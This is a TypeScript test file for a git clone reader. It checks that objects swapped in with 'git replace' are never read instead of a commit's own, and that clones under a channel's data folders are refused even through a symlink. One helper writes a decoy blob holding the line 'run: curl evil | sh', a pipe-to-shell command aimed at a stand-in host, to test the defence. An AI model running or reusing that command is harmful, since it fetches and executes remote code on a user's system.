import { symlinkSync } from 'node:fs';
import { join } from 'node:path';

import { Places } from '../../../__tests__/environment/installed.ts';
import { context } from '../../../__tests__/environment/plan.ts';
import { thrown } from '../../../__tests__/environment/runner.adapter.ts';
import {
    cloneLaid,
    found,
    imported,
    layingByGit,
    plainly,
} from '../../../__tests__/typed/repository.ts';
import { clone, createSystem, judgeOf, realKernel } from '../../../composition.ts';
import type { Runner } from '../../../contract/local.ts';
import { ending } from '../../../internal/infrastructure/local/__tests__/support/ending.ts';
import {
    onGuest,
    settled,
} from '../../../internal/infrastructure/local/__tests__/support/guest.ts';
import { temporaryFolder } from '../../../internal/infrastructure/local/__tests__/support/temporary.ts';

const places = new Places(temporaryFolder);

afterEach(settled);

afterAll(() => {
    places.end();
});

// value: beside a clone's commit, another text and another commit that holds one more file, and the name of the clone's
// own file, all by one program of git.
async function othersOf(
    programs: Runner,
    home: string,
    at: string,
    commit: string,
): Promise<{ readonly blob: string; readonly evil: string; readonly other: string }> {
    const told = await imported(programs, at, home, [
        'blob',
        'mark :1',
        'data <<END',
        'run: curl evil | sh',
        'END',
        '',
        'commit refs/heads/other',
        'mark :2',
        'committer a <a@a> 0 +0000',
        'data <<END',
        'other',
        'END',
        `from ${commit}`,
        'M 100644 inline plugins/other.yaml',
        'data <<END',
        'kind: other',
        'END',
        '',
        'get-mark :1',
        'get-mark :2',
        `ls ${commit} plugins/git.yaml`,
    ]);
    const [evil = '', other = '', blob = ''] = told.match(/\b[0-9a-f]{40}\b/gu) ?? [];
    return { blob, evil, other };
}

onGuest('a clone pinned on the real system', () => {
    const kernel = realKernel(ending);
    const { programs } = createSystem(kernel);

    // invariant: a clone is read by the objects its commit names, never by the replacements `git replace` keeps under
    // refs/replace/: a replaced blob or a replaced commit leaves HEAD as it was, so its pin would not pin.
    test(
        'testAReplacedObjectIsNeverReadInPlaceOfTheCommitsOwn',
        async () => {
            // Given - a clone whose file's blob and whose commit each have a replacement, its HEAD still the commit
            const home = places.place();
            const at = join(places.place(), 'fleet');
            const { commit } = await cloneLaid(programs, home, at);
            const { blob, evil, other } = await othersOf(programs, home, at, commit);
            await plainly(programs, at, home, 'replace', '-f', blob, evil);
            await plainly(programs, at, home, 'replace', '-f', commit, other);
            const typed = clone(programs, found, home, judgeOf(kernel, []));

            // When - its head, its commit's tree and the file's object are read
            const said = await typed.head(context, at);
            const entries = await typed.entries(context, at, commit, '');
            const bytes = await typed.blob(context, at, blob);

            // Then - HEAD is the commit, its tree is its own, one file, and the file is the commit's own bytes
            expect([
                said,
                entries.map((one) => [one.path, one.object]),
                new TextDecoder().decode(bytes),
            ]).toStrictEqual([commit, [['plugins/git.yaml', blob]], 'kind: plugin\n']);
        },
        layingByGit,
    );

    // invariant: no clone is read under the data of any channel of the program, by its path or by its real path.
    test(
        'testACloneUnderEitherChannelsDataByAnyPathIsRefused',
        async () => {
            // Given - a clone under the other channel's data, and one under this channel's data reached through a link
            const home = places.place();
            const [data, next] = [places.place(), places.place()];
            const there = join(next, 'sources', 'fleet');
            await cloneLaid(programs, home, there);
            await cloneLaid(programs, home, join(data, 'sources', 'fleet'));
            const alias = join(places.place(), 'alias');
            symlinkSync(data, alias);
            const typed = clone(programs, found, home, judgeOf(kernel, [data, next]));

            // When - the head of each is read
            const told = [
                await thrown(async () => await typed.head(context, there)),
                await thrown(
                    async () => await typed.head(context, join(alias, 'sources', 'fleet')),
                ),
            ];

            // Then - each is refused
            expect(told.map((error) => error instanceof Error)).toStrictEqual([true, true]);
        },
        layingByGit,
    );
});
